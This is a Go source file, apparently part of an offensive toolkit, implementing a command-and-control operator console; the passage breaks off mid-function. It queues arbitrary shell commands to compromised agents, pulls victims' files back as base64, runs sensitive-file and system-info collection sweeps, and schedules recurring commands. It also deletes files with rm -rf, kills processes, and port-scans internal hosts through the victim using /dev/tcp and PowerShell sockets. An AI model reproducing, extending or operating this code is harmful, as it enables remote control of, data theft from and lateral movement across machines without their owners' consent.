package server

// c2_classic.go — Classic C2 console (UI ported from github.com/Kxiandaoyan/github-C2
// web-controller). The frontend is embedded verbatim; this file adapts the API by translating the
// reference frontend's Flask endpoints onto goc2 (session = Agent, task = command, polling = SSE push).

import (
	"context"
	"crypto/rand"
	"embed"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"github.com/Autumn-27/artex/server/perm"
	"io"
	"net/http"
	"path"
	"regexp"
	"strings"
	"sync"
	"time"
	"unicode/utf8"
)

//go:embed c2classic/index.html
var c2classicIndex []byte

//go:embed c2classic/static
var c2classicStatic embed.FS

// ───────────────────────── SSE hub ─────────────────────────

type classicHub struct {
	mu   sync.Mutex
	subs map[chan []byte]struct{}
}

var c2xHub = &classicHub{subs: map[chan []byte]struct{}{}}

func (h *classicHub) sub() chan []byte {
	ch := make(chan []byte, 64)
	h.mu.Lock()
	h.subs[ch] = struct{}{}
	h.mu.Unlock()
	return ch
}

func (h *classicHub) unsub(ch chan []byte) {
	h.mu.Lock()
	delete(h.subs, ch)
	h.mu.Unlock()
}

func (h *classicHub) publish(event string, data any) {
	b, err := json.Marshal(data)
	if err != nil {
		return
	}
	msg := []byte("event: " + event + "\ndata: " + string(b) + "\n\n")
	h.mu.Lock()
	defer h.mu.Unlock()
	for ch := range h.subs {
		select {
		case ch <- msg:
		default: // slow consumers drop frames (the terminal falls back to pulling messages)
		}
	}
}

// ───────────────────────── state cache ─────────────────────────

type classicEntry struct {
	Name  string `json:"name"`
	IsDir bool   `json:"is_dir"`
	Size  int64  `json:"size"`
}

type classicSnap struct {
	ID          int64  `json:"id"`
	Content     string `json:"content"`
	CollectedAt string `json:"collected_at"`
}

var c2x = struct {
	mu        sync.Mutex
	files     map[string]map[string][]classicEntry
	sysinfo   map[string]classicSnap
	sensitive map[string]classicSnap
	siSeq     map[string][]classicSnap
	seSeq     map[string][]classicSnap
	seen      map[string]map[string]bool
	lastAgent string
	pollerOn  bool
}{
	files:     map[string]map[string][]classicEntry{},
	sysinfo:   map[string]classicSnap{},
	sensitive: map[string]classicSnap{},
	siSeq:     map[string][]classicSnap{},
	seSeq:     map[string][]classicSnap{},
	seen:      map[string]map[string]bool{},
}

func c2xRandID() string {
	b := make([]byte, 8)
	rand.Read(b)
	return "cl_" + hex.EncodeToString(b)
}

// ───────────────────────── poller (SSE data source) ─────────────────────────

func (s *Server) c2xPollerStart() {
	c2x.mu.Lock()
	if c2x.pollerOn {
		c2x.mu.Unlock()
		return
	}
	c2x.pollerOn = true
	c2x.mu.Unlock()
	go func() {
		tk := time.NewTicker(2 * time.Second)
		defer tk.Stop()
		first := true
		for range tk.C {
			s.c2xPollOnce(first)
			first = false
		}
	}()
}

func (s *Server) c2xPollOnce(first bool) {
	ctx, cancel := context.WithTimeout(context.Background(), 6*time.Second)
	defer cancel()
	clients, err := c2Client().ListClients(ctx, nil)
	if err != nil {
		return
	}
	agents := c2xAgentShape(clients)
	if aj, e := json.Marshal(agents); e == nil && string(aj) != c2x.lastAgent {
		c2x.lastAgent = string(aj)
		if !first {
			c2xHub.publish("agents_updated", map[string]any{"agents": agents})
		}
	}
	for _, c := range clients {
		m, ok := c.(map[string]any)
		if !ok {
			continue
		}
		id, _ := m["id"].(string)
		if id == "" {
			continue
		}
		tasks, err := c2Client().ListTasks(ctx, id, nil)
		if err != nil {
			continue
		}
		c2x.mu.Lock()
		if c2x.seen[id] == nil {
			c2x.seen[id] = map[string]bool{}
		}
		seen := c2x.seen[id]
		c2x.mu.Unlock()
		for _, t := range tasks {
			tm, ok := t.(map[string]any)
			if !ok {
				continue
			}
			tid, _ := tm["id"].(string)
			if tid == "" || seen[tid] {
				continue
			}
			status, _ := tm["status"].(string)
			if status != "done" && status != "failed" {
				continue // unfinished tasks are not marked seen — push only after completion (otherwise they get marked seen while queued and are never pushed)
			}
			seen[tid] = true
			if first {
				continue // the first frame does not push historical tasks (the messages endpoint pulls them instead)
			}
			typ, _ := tm["type"].(string)
			args, _ := tm["args"].(map[string]any)
			out, _ := tm["output"].(string)
			errs, _ := tm["error"].(string)
			createdAt, _ := tm["createdAt"].(string)
			switch typ {
			case "download":
				p, _ := args["path"].(string)
				size := int64(len(out)) * 3 / 4
				fname := path.Base(strings.ReplaceAll(p, "\\", "/"))
				if raw, e := base64.StdEncoding.DecodeString(strings.TrimSpace(out)); e == nil {
					s.c2xLibSave(id, fname, raw)
					size = int64(len(raw))
				}
				c2xHub.publish("file_downloaded", map[string]any{
					"agent_id": id, "filename": fname, "size": size, "method": "direct",
				})
			case "upload":
				// an upload produces no terminal output
			default:
				if errs != "" {
					out = "[ERROR] " + errs
				}
				c2xHub.publish("response", map[string]any{
					"agent_id": id, "response_to": tid, "content": out, "timestamp": createdAt,
				})
			}
		}
	}
}

// c2xAgentShape maps goc2 clients → the reference frontend's Agent card shape.
func c2xAgentShape(clients []any) []map[string]any {
	out := []map[string]any{}
	now := time.Now()
	for _, c := range clients {
		m, ok := c.(map[string]any)
		if !ok {
			continue
		}
		id, _ := m["id"].(string)
		if id == "" {
			continue
		}
		lastBeacon, _ := m["lastBeacon"].(string)
		var ago any
		if ts, err := time.Parse(time.RFC3339Nano, lastBeacon); err == nil {
			v := int(now.Sub(ts).Seconds())
			if v < 0 {
				v = 0
			}
			ago = v
		}
		priv, _ := m["privilege"].(string)
		if priv == "" {
			priv = "user"
		}
		hostname, _ := m["hostname"].(string)
		user, _ := m["username"].(string)
		osType, _ := m["osType"].(string)
		arch, _ := m["arch"].(string)
		note, _ := m["notes"].(string)
		out = append(out, map[string]any{
			"id": id, "hostname": hostname, "username": user, "os": osType,
			"arch": arch, "privilege": priv, "note": note,
			"repo": "FORANG", "channel": "worker", "version": "goc2",
			"last_seen": lastBeacon, "last_reply_ago": ago,
		})
	}
	return out
}

// ───────────────────────── static assets + SSE ─────────────────────────

func (s *Server) c2classicPage(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Write(c2classicIndex)
}

func (s *Server) c2classicStatic(w http.ResponseWriter, r *http.Request) {
	p := r.PathValue("p")
	if p == "" || strings.Contains(p, "..") {
		http.NotFound(w, r)
		return
	}
	b, err := c2classicStatic.ReadFile("c2classic/static/" + p)
	if err != nil {
		http.NotFound(w, r)
		return
	}
	switch {
	case strings.HasSuffix(p, ".css"):
		w.Header().Set("Content-Type", "text/css; charset=utf-8")
	case strings.HasSuffix(p, ".js"):
		w.Header().Set("Content-Type", "application/javascript; charset=utf-8")
	}
	// Iterating often: disable heuristic caching so a refresh fetches the new build (a stale app.js cache once made the whole panel look like 404s)
	w.Header().Set("Cache-Control", "no-cache")
	w.Write(b)
}

func (s *Server) c2classicStream(w http.ResponseWriter, r *http.Request) {
	// Auth is handled by requireAuth's one-time ?ticket= (isSSEPath matches the /stream suffix)
	fl, ok := w.(http.Flusher)
	if !ok {
		writeErr(w, 500, "streaming unsupported")
		return
	}
	s.c2xPollerStart()
	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	w.Write([]byte(": connected\n\n"))
	fl.Flush()
	ch := c2xHub.sub()
	defer c2xHub.unsub(ch)
	heartbeat := time.NewTicker(15 * time.Second)
	defer heartbeat.Stop()
	for {
		select {
		case msg := <-ch:
			if _, err := w.Write(msg); err != nil {
				return
			}
			fl.Flush()
		case <-heartbeat.C:
			if _, err := w.Write([]byte(": hb\n\n")); err != nil {
				return
			}
			fl.Flush()
		case <-r.Context().Done():
			return
		}
	}
}

// ───────────────────────── adapted API ─────────────────────────

func (s *Server) c2xAgents(w http.ResponseWriter, r *http.Request) {
	clients, err := c2Client().ListClients(r.Context(), nil)
	if err != nil {
		writeC2Err(w, err)
		return
	}
	s.c2xPollerStart()
	writeJSON(w, 200, map[string]any{"agents": c2xAgentShape(clients), "warnings": []string{}})
}

func (s *Server) c2xAgentNote(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	if id == "" {
		writeErr(w, 400, "bad id")
		return
	}
	if r.Method == "GET" {
		clients, _ := c2Client().ListClients(r.Context(), nil)
		for _, c := range clients {
			if m, ok := c.(map[string]any); ok {
				if cid, _ := m["id"].(string); cid == id {
					note, _ := m["notes"].(string)
					writeJSON(w, 200, map[string]any{"note": note})
					return
				}
			}
		}
		writeJSON(w, 200, map[string]any{"note": ""})
		return
	}
	var b struct {
		Note string `json:"note"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json")
		return
	}
	if err := c2Client().UpdateNotes(r.Context(), id, truncateStr(b.Note, 500)); err != nil {
		writeErr(w, 502, "update failed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// c2xCommand mirrors the reference frontend's /api/command: file/collection commands are intercepted synchronously, the rest go to the goc2 queue.
func (s *Server) c2xCommand(w http.ResponseWriter, r *http.Request) {
	var b struct {
		AgentID string `json:"agent_id"`
		Command string `json:"command"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.AgentID == "" || strings.TrimSpace(b.Command) == "" {
		writeErr(w, 400, "agent_id and command required")
		return
	}
	s.c2xPollerStart()
	cmd := strings.TrimSpace(b.Command)
	isWin := s.c2IsWin(r.Context(), b.AgentID)

	switch {
	case cmd == "ls" || cmd == "dir" || strings.HasPrefix(cmd, "ls ") || strings.HasPrefix(cmd, "dir "):
		s.c2xFileListCmd(w, r, b.AgentID, cmd, isWin)
		return
	case strings.HasPrefix(cmd, "readfile "):
		s.c2xFilePreview(w, r, b.AgentID, strings.TrimSpace(strings.TrimPrefix(cmd, "readfile ")), isWin)
		return
	case strings.HasPrefix(cmd, "upload "):
		p := strings.Trim(strings.TrimSpace(strings.TrimPrefix(cmd, "upload ")), "\"")
		tid, err := c2Client().EnqueueTask(r.Context(), b.AgentID, "download", map[string]any{"path": p})
		if err != nil {
			writeErr(w, 502, "failed to dispatch download task: "+err.Error())
			return
		}
		writeJSON(w, 200, map[string]any{"command_id": tid, "command": cmd})
		return
	case strings.HasPrefix(cmd, "rm "):
		s.c2xFileDelete(w, r, b.AgentID, cmd, isWin)
		return
	case cmd == "sysinfo":
		s.c2xCollect(w, r, b.AgentID, "sysinfo", isWin)
		return
	case cmd == "sensitive":
		s.c2xCollect(w, r, b.AgentID, "sensitive", isWin)
		return
	case strings.HasPrefix(cmd, "schedule "):
		s.c2xScheduleCmd(w, r, b.AgentID, cmd, isWin)
		return
	}

	cmd = strings.TrimPrefix(cmd, "interactive:")
	tid, err := c2Client().EnqueueTask(r.Context(), b.AgentID, "exec", map[string]any{"cmd": cmd})
	if err != nil {
		writeErr(w, 502, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"command_id": tid, "command": cmd})
}

// c2xFileListCmd ls/dir → directory listing (cache + file_list event).
func (s *Server) c2xFileListCmd(w http.ResponseWriter, r *http.Request, agent, cmd string, isWin bool) {
	p := strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(cmd, "ls"), "dir"))
	if p == "" {
		if isWin {
			p = "C:\\Users\\Public"
		} else {
			p = "/root"
		}
	}
	p = strings.Trim(p, "\"")
	// A Windows session receiving a unix-style path (stale frontend cache / manual entry) → fall back to the home directory
	if isWin && (strings.HasPrefix(p, "/") || p == "") {
		p = "C:\\Users\\Public"
	}
	if !isWin && (p == "" || strings.HasPrefix(p, "C:")) {
		p = "/root"
	}
	var execCmd string
	if isWin {
		execCmd = "dir /A \"" + p + "\""
	} else {
		execCmd = "ls -la \"" + p + "\""
	}
	out, err := s.c2ExecAndWait(r, agent, execCmd)
	entries := []classicEntry{}
	if err == nil {
		entries = c2xParseEntries(out, isWin)
	}
	c2x.mu.Lock()
	if c2x.files[agent] == nil {
		c2x.files[agent] = map[string][]classicEntry{}
	}
	c2x.files[agent][p] = entries
	c2x.mu.Unlock()
	c2xHub.publish("file_list", map[string]any{"agent_id": agent, "path": p, "entries": entries})
	writeJSON(w, 200, map[string]any{"command_id": c2xRandID(), "command": cmd})
}

// c2xFilePreview readfile → preview payload (text via content, binary via b64, ≤96KB).
func (s *Server) c2xFilePreview(w http.ResponseWriter, r *http.Request, agent, p string, isWin bool) {
	var execCmd string
	if isWin {
		execCmd = psOneLiner("$b=[IO.File]::ReadAllBytes('" + strings.ReplaceAll(p, "'", "''") + "'); if($b.Length -gt 98304){Write-Output 'TOO_LARGE'} else {[Convert]::ToBase64String($b)}")
	} else {
		execCmd = "if [ $(stat -c%s \"" + p + "\") -gt 98304 ]; then echo TOO_LARGE; else base64 -w0 \"" + p + "\"; fi"
	}
	out, err := s.c2ExecAndWait(r, agent, execCmd)
	payload := map[string]any{"path": p}
	switch {
	case err != nil:
		payload["content"] = "[preview failed] " + err.Error()
	case strings.TrimSpace(out) == "TOO_LARGE":
		payload["content"] = "[FILE_PREVIEW_NOTICE] too large (>96KB)"
	default:
		if raw, e := base64.StdEncoding.DecodeString(strings.TrimSpace(out)); e == nil {
			payload["size"] = len(raw)
			if utf8.Valid(raw) {
				payload["content"] = string(raw)
			} else {
				payload["b64"] = base64.StdEncoding.EncodeToString(raw)
			}
		} else {
			payload["content"] = "[preview failed] base64 decode failed: " + truncateStr(out, 80)
		}
	}
	c2xHub.publish("file_preview", map[string]any{"agent_id": agent, "data": c2xJSON(payload)})
	writeJSON(w, 200, map[string]any{"command_id": c2xRandID(), "command": "readfile " + p})
}

// c2xFileDelete rm → OS-aware delete.
func (s *Server) c2xFileDelete(w http.ResponseWriter, r *http.Request, agent, cmd string, isWin bool) {
	p := strings.Trim(strings.TrimSpace(strings.TrimPrefix(cmd, "rm ")), "\"")
	p = strings.TrimPrefix(strings.TrimPrefix(p, "-f "), "-rf ")
	var execCmd string
	if isWin {
		execCmd = "del /F /Q \"" + p + "\" 2>nul || rmdir /S /Q \"" + p + "\""
	} else {
		execCmd = "rm -rf \"" + p + "\""
	}
	out, err := s.c2ExecAndWait(r, agent, execCmd)
	msg := "deleted: " + p
	if err != nil {
		msg = "[delete failed] " + err.Error()
	} else if strings.TrimSpace(out) != "" {
		msg = out
	}
	c2xHub.publish("response", map[string]any{"agent_id": agent, "response_to": "", "content": msg, "timestamp": time.Now().Format(time.RFC3339)})
	writeJSON(w, 200, map[string]any{"command_id": c2xRandID(), "command": cmd})
}

// c2xScheduleCmd schedule add/ls/rm/clear → FORANG c2ScheduleCmd。
func (s *Server) c2xScheduleCmd(w http.ResponseWriter, r *http.Request, agent, cmd string, isWin bool) {
	fields := strings.Fields(cmd)
	verb := ""
	if len(fields) >= 2 {
		verb = fields[1]
	}
	var secs int
	var sub string
	var jobID int
	switch verb {
	case "add":
		if len(fields) >= 4 {
			fmt.Sscanf(fields[2], "%d", &secs)
			sub = strings.Join(fields[3:], " ")
		}
	case "rm":
		if len(fields) >= 3 {
			fmt.Sscanf(fields[2], "%d", &jobID)
		}
	case "ls", "clear":
	default:
		writeErr(w, 400, "schedule add <secs> <cmd> / ls / rm <id> / clear")
		return
	}
	if verb == "add" && (secs < 10 || sub == "") {
		writeErr(w, 400, "the interval must be ≥10 seconds and the command must not be empty")
		return
	}
	execCmd := c2ScheduleCmd(isWin, verb, secs, sub, jobID)
	out, err := s.c2ExecAndWait(r, agent, execCmd)
	content := out
	if err != nil {
		content = "[schedule failed] " + err.Error()
	}
	c2xHub.publish("response", map[string]any{
		"agent_id": agent, "response_to": "", "content": content,
		"timestamp": time.Now().Format(time.RFC3339),
	})
	writeJSON(w, 200, map[string]any{"command_id": c2xRandID(), "command": cmd})
}

// c2xCollect sysinfo/sensitive collection (async: 9 commands take 30–70 seconds, so running it
// synchronously would hang the button / time out the HTTP request — return immediately and deliver
// the result to the frontend via an SSE event once done).
func (s *Server) c2xCollect(w http.ResponseWriter, r *http.Request, agent, kind string, isWin bool) {
	// Separate ctx: r.Context() is cancelled as soon as the handler returns, so every call inside the goroutine would fail instantly
	go s.c2xCollectRun(context.Background(), agent, kind, isWin)
	writeJSON(w, 200, map[string]any{"command_id": c2xRandID(), "command": kind})
}

func (s *Server) c2xCollectRun(ctx context.Context, agent, kind string, isWin bool) {
	var cmds []string
	if kind == "sysinfo" {
		cmds = c2SysinfoCmds(isWin)
	} else {
		cmds = c2SensitiveCmds(isWin)
	}
	var sb strings.Builder
	if kind == "sysinfo" {
		sb.WriteString("===== System Information Snapshot =====\n\n")
	} else {
		sb.WriteString("===== Sensitive File Scan =====\n\n")
	}
	cli := c2Client()
	for _, c := range cmds {
		out, err := c2RunTaskWait(ctx, cli, agent, "exec", map[string]any{"cmd": c}, 90*time.Second)
		if err != nil {
			if kind == "sysinfo" {
				sb.WriteString(fmt.Sprintf("--- %s ---\n[error] %s\n\n", c, err.Error()))
			}
			continue
		}
		if strings.TrimSpace(out) != "" {
			sb.WriteString(fmt.Sprintf("--- %s ---\n%s\n\n", c, out))
		}
	}
	snap := classicSnap{
		ID:          time.Now().Unix(),
		Content:     sb.String(),
		CollectedAt: time.Now().Format(time.RFC3339),
	}
	c2x.mu.Lock()
	if kind == "sysinfo" {
		c2x.sysinfo[agent] = snap
		c2x.siSeq[agent] = append([]classicSnap{snap}, c2x.siSeq[agent]...)
		if len(c2x.siSeq[agent]) > 10 {
			c2x.siSeq[agent] = c2x.siSeq[agent][:10]
		}
	} else {
		c2x.sensitive[agent] = snap
		c2x.seSeq[agent] = append([]classicSnap{snap}, c2x.seSeq[agent]...)
		if len(c2x.seSeq[agent]) > 10 {
			c2x.seSeq[agent] = c2x.seSeq[agent][:10]
		}
	}
	c2x.mu.Unlock()
	c2xHub.publish(kind, map[string]any{
		"agent_id": agent, "content": snap.Content, "collected_at": snap.CollectedAt, "id": snap.ID,
	})
	s.c2Audit(agent, "", kind+"_collect", "classic")
}

func (s *Server) c2xMessages(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	tasks, err := c2Client().ListTasks(r.Context(), id, nil)
	if err != nil {
		writeErr(w, 502, err.Error())
		return
	}
	msgs := []map[string]any{}
	cmdHist := map[string]string{}
	for _, t := range tasks {
		tm, ok := t.(map[string]any)
		if !ok {
			continue
		}
		tid, _ := tm["id"].(string)
		typ, _ := tm["type"].(string)
		if typ != "exec" {
			continue
		}
		args, _ := tm["args"].(map[string]any)
		created, _ := tm["createdAt"].(string)
		out, _ := tm["output"].(string)
		errs, _ := tm["error"].(string)
		cmdStr, _ := args["cmd"].(string)
		if cmdStr == "" {
			continue
		}
		cmdHist[tid] = cmdStr
		msgs = append(msgs, map[string]any{
			"is_command": true, "content": cmdStr, "command_id": tid, "timestamp": created,
		})
		if out != "" || errs != "" {
			msgs = append(msgs, map[string]any{
				"is_command": false, "content": out, "response_to": tid, "timestamp": created,
			})
		}
	}
	writeJSON(w, 200, map[string]any{"messages": msgs, "command_history": cmdHist})
}

func (s *Server) c2xHistoryClear(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"ok": true, "cleared": []string{}, "warnings": []string{}})
}

func (s *Server) c2xFilesGet(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	p := r.URL.Query().Get("path")
	if p == "" {
		p = "/root"
	}
	c2x.mu.Lock()
	var entries []classicEntry
	if m := c2x.files[id]; m != nil {
		if es, ok := m[p]; ok {
			entries = es
		}
	}
	c2x.mu.Unlock()
	if entries == nil {
		entries = []classicEntry{}
	}
	writeJSON(w, 200, map[string]any{"path": p, "entries": entries})
}

func (s *Server) c2xFilesUpload(w http.ResponseWriter, r *http.Request) {
	if err := r.ParseMultipartForm(64 << 20); err != nil {
		writeErr(w, 400, "multipart: "+err.Error())
		return
	}
	agent := r.FormValue("agent_id")
	dest := r.FormValue("dest_path")
	if dest == "" {
		dest = r.FormValue("dest_dir")
	}
	f, hdr, err := r.FormFile("file")
	if err != nil || agent == "" {
		writeErr(w, 400, "Missing file or agent_id")
		return
	}
	defer f.Close()
	data, err := io.ReadAll(io.LimitReader(f, 48<<20))
	if err != nil {
		writeErr(w, 500, "read: "+err.Error())
		return
	}
	dest = strings.TrimRight(strings.ReplaceAll(dest, "\\", "/"), "/")
	full := dest + "/" + hdr.Filename
	const chunk = 256 * 1024
	total := (len(data) + chunk - 1) / chunk
	for i := 0; i < total; i++ {
		end := (i + 1) * chunk
		if end > len(data) {
			end = len(data)
		}
		arg := map[string]any{"path": full, "data": base64.StdEncoding.EncodeToString(data[i*chunk : end])}
		if _, err := c2Client().EnqueueTask(r.Context(), agent, "upload", arg); err != nil {
			writeErr(w, 502, fmt.Sprintf("chunk %d failed: %v", i, err))
			return
		}
	}
	s.c2Audit(agent, "", "file_to_agent", fmt.Sprintf("%s → %s (%d chunks)", hdr.Filename, full, total))
	writeJSON(w, 200, map[string]any{"ok": true, "total": total, "filename": hdr.Filename})
}

func (s *Server) c2xSysinfo(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	sid := r.PathValue("sid")
	c2x.mu.Lock()
	defer c2x.mu.Unlock()
	if sid != "" {
		for _, sn := range c2x.siSeq[id] {
			if fmt.Sprint(sn.ID) == sid {
				writeJSON(w, 200, map[string]any{"content": sn.Content})
				return
			}
		}
		writeJSON(w, 200, map[string]any{"content": ""})
		return
	}
	writeJSON(w, 200, map[string]any{"latest": c2x.sysinfo[id], "history": c2x.siSeq[id]})
}

func (s *Server) c2xSensitive(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	sid := r.PathValue("sid")
	c2x.mu.Lock()
	defer c2x.mu.Unlock()
	if sid != "" {
		for _, sn := range c2x.seSeq[id] {
			if fmt.Sprint(sn.ID) == sid {
				writeJSON(w, 200, map[string]any{"content": sn.Content})
				return
			}
		}
		writeJSON(w, 200, map[string]any{"content": ""})
		return
	}
	writeJSON(w, 200, map[string]any{"latest": c2x.sensitive[id], "history": c2x.seSeq[id]})
}

func (s *Server) c2xStats(w http.ResponseWriter, r *http.Request) {
	clients, err := c2Client().ListClients(r.Context(), nil)
	if err != nil {
		writeErr(w, 502, err.Error())
		return
	}
	total, online, idle, offline := 0, 0, 0, 0
	for _, c := range clients {
		if m, ok := c.(map[string]any); ok {
			total++
			switch m["status"] {
			case "active":
				online++
			case "idle":
				idle++
			default:
				offline++
			}
		}
	}
	var n24 int
	_ = s.m.PG().QueryRow(`SELECT count(*) FROM c2_audit WHERE created_at > now() - interval '24 hours'`).Scan(&n24)
	writeJSON(w, 200, map[string]any{
		"agents_total": total, "agents_online": online, "agents_idle": idle, "agents_offline": offline,
		"msgs_24h": n24, "cmds_24h": n24,
	})
}

func (s *Server) c2xAudit(w http.ResponseWriter, r *http.Request) {
	rows, err := s.m.PG().Query(`SELECT id, COALESCE(session_id,''), COALESCE(action,''), COALESCE(detail,''), created_at
		FROM c2_audit ORDER BY id DESC LIMIT 200`)
	if err != nil {
		writeJSON(w, 200, map[string]any{"entries": []any{}})
		return
	}
	defer rows.Close()
	out := []map[string]any{}
	for rows.Next() {
		var id int64
		var sid, action, detail string
		var ts time.Time
		if err := rows.Scan(&id, &sid, &action, &detail, &ts); err != nil {
			continue
		}
		out = append(out, map[string]any{
			"ts": ts.Format("01-02 15:04:05"), "operator": "forang",
			"action": action, "agent_id": sid, "detail": detail,
		})
	}
	writeJSON(w, 200, map[string]any{"entries": out})
}

func (s *Server) c2xVersion(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"version": "forang-classic-1.0", "channel": "goc2"})
}

func (s *Server) c2xSettings(w http.ResponseWriter, r *http.Request) {
	if r.Method == "POST" {
		writeJSON(w, 200, map[string]any{"ok": true})
		return
	}
	writeJSON(w, 200, map[string]any{
		"password_set": true, "poll_interval": 30, "issue_limit": 50,
		"web_username": "forang", "always_poll": false,
		"worker_urls": "(goc2 built-in)", "github_token": "", "notion_token": "",
	})
}

func (s *Server) c2xStubOK(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"ok": true})
}

// ───────────────────────── directory listing parsing (Go port of parseLs/parseDirWin) ─────────────────────────

var (
	winDirRe = regexp.MustCompile(`^(\d{4}[/-]\d{2}[/-]\d{2}\s+\d{2}:\d{2}(?:\s*[AP]M)?|\d{1,2}[/-]\d{1,2}[/-]\d{4}\s+\d{1,2}:\d{2}\s*[AP]M)\s+(<DIR>|<JUNCTION>|<SYMLINKD>|[\d,\.]+)\s+(.+)$`)
	lsRe     = regexp.MustCompile(`^([\-dlbcps][rwxst\-]{9,})\s+\d+\s+\S+\s+\S+\s+(\d+)\s+(\S+\s+\S+\s+[\d:]+|\d+月\d+日\s+[\d:]+|\d{4}-\d{2}-\d{2}\s+[\d:]+)\s+(.+)$`)
)

// parseWinSize "6,868,480" → int64。
func parseWinSize(s string) int64 {
	var n int64
	for _, c := range s {
		if c >= '0' && c <= '9' {
			n = n*10 + int64(c-'0')
		}
	}
	return n
}

func c2xParseEntries(out string, isWin bool) []classicEntry {
	lines := strings.Split(out, "\n")
	entries := []classicEntry{}
	for _, ln := range lines {
		cl := strings.TrimSpace(strings.TrimRight(ln, "\r"))
		if cl == "" {
			continue
		}
		if isWin {
			m := winDirRe.FindStringSubmatch(cl)
			if m == nil {
				continue
			}
			name := strings.TrimSpace(m[3])
			if name == "" || name == "." {
				continue
			}
			isDir := strings.HasPrefix(m[2], "<")
			var size int64
			if !isDir {
				size = parseWinSize(m[2])
			}
			entries = append(entries, classicEntry{Name: name, IsDir: isDir || name == "..", Size: size})
			continue
		}
		if strings.HasPrefix(cl, "total") {
			continue
		}
		m := lsRe.FindStringSubmatch(cl)
		if m == nil {
			continue
		}
		name := strings.SplitN(strings.TrimSpace(m[4]), " -> ", 2)[0]
		if name == "." {
			continue
		}
		var size int64
		fmt.Sscanf(m[2], "%d", &size)
		entries = append(entries, classicEntry{Name: name, IsDir: strings.HasPrefix(m[1], "d") || name == "..", Size: size})
	}
	return entries
}

// ───────────────────────── FORANG feature panel endpoints ─────────────────────────

// c2xProcList process list (win = tasklist CSV, linux = ps aux).
func (s *Server) c2xProcList(w http.ResponseWriter, r *http.Request) {
	id := r.URL.Query().Get("agent_id")
	if id == "" {
		writeErr(w, 400, "agent_id is required")
		return
	}
	isWin := s.c2IsWin(r.Context(), id)
	var out string
	var err error
	if isWin {
		out, err = s.c2ExecAndWait(r, id, "tasklist /FO CSV /NH")
	} else {
		out, err = s.c2ExecAndWait(r, id, "ps aux | head -120")
	}
	if err != nil {
		writeErr(w, 502, "execution failed: "+err.Error())
		return
	}
	type proc struct {
		PID  string `json:"pid"`
		Name string `json:"name"`
		Mem  string `json:"mem"`
		Cmd  string `json:"cmd,omitempty"`
	}
	procs := []proc{}
	for _, ln := range strings.Split(out, "\n") {
		cl := strings.TrimSpace(strings.TrimRight(ln, "\r"))
		if cl == "" {
			continue
		}
		if isWin {
			// "name.exe","1234","Console","1","12,776 K"
			m := procCSVRe.FindStringSubmatch(cl)
			if m == nil {
				continue
			}
			procs = append(procs, proc{PID: m[2], Name: m[1], Mem: m[3]})
			continue
		}
		f := strings.Fields(cl)
		if len(f) < 11 || f[1] == "PID" {
			continue
		}
		procs = append(procs, proc{PID: f[1], Cmd: strings.Join(f[10:], " ")[:c2xMin(90, len(strings.Join(f[10:], " ")))], Mem: f[3]})
	}
	s.c2GraphAction(id, "collect", "Process list collection", fmt.Sprintf("%d processes", len(procs)), true)
	writeJSON(w, 200, map[string]any{"procs": procs, "is_win": isWin})
}

var procCSVRe = regexp.MustCompile(`^"([^"]+)","(\d+)","[^"]*","\d+","([^"]*)"$`)

func c2xMin(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// c2xProcKill terminates a process.
func (s *Server) c2xProcKill(w http.ResponseWriter, r *http.Request) {
	var b struct {
		AgentID string `json:"agent_id"`
		PID     string `json:"pid"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.AgentID == "" || b.PID == "" {
		writeErr(w, 400, "agent_id and pid are required")
		return
	}
	var cmd string
	if s.c2IsWin(r.Context(), b.AgentID) {
		cmd = "taskkill /F /PID " + b.PID
	} else {
		cmd = "kill -9 " + b.PID
	}
	out, err := s.c2ExecAndWait(r, b.AgentID, cmd)
	msg := "killed " + b.PID
	if err != nil {
		msg = "[failed] " + err.Error()
	} else if strings.TrimSpace(out) != "" {
		msg = out
	}
	s.c2Audit(b.AgentID, "", "proc_kill", "pid="+b.PID)
	s.c2GraphAction(b.AgentID, "action", "Kill process "+b.PID, msg, err == nil)
	writeJSON(w, 200, map[string]any{"output": msg})
}

// c2xNetScan port scan (using the target host as a pivot; win = PS TcpClient, linux = bash /dev/tcp).
func (s *Server) c2xNetScan(w http.ResponseWriter, r *http.Request) {
	var b struct {
		AgentID string `json:"agent_id"`
		Host    string `json:"host"`
		Ports   []int  `json:"ports"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.AgentID == "" || b.Host == "" || len(b.Ports) == 0 {
		writeErr(w, 400, "agent_id/host/ports are required")
		return
	}
	isWin := s.c2IsWin(r.Context(), b.AgentID)
	var cmd string
	if isWin {
		pl := make([]string, len(b.Ports))
		for i, p := range b.Ports {
			pl[i] = fmt.Sprint(p)
		}
		script := fmt.Sprintf("foreach($p in @(%s)){ $c=New-Object Net.Sockets.TcpClient; $a=$c.BeginConnect('%s',$p,$null,$null); if($a.AsyncWaitHandle.WaitOne(900) -and $c.Connected){ Write-Output ('OPEN %s:' + $p) }; $c.Close() }; Write-Output 'SCAN-DONE'",
			strings.Join(pl, ","), b.Host, b.Host)
		cmd = psOneLiner(script)
	} else {
		pl := make([]string, len(b.Ports))
		for i, p := range b.Ports {
			pl[i] = fmt.Sprint(p)
		}
		cmd = fmt.Sprintf(`bash -c 'for p in %s; do (echo >/dev/tcp/%s/\$p) 2>\/dev/null && echo "OPEN %s:\$p"; done; echo SCAN-DONE'`,
			strings.Join(pl, " "), b.Host, b.Host)
	}
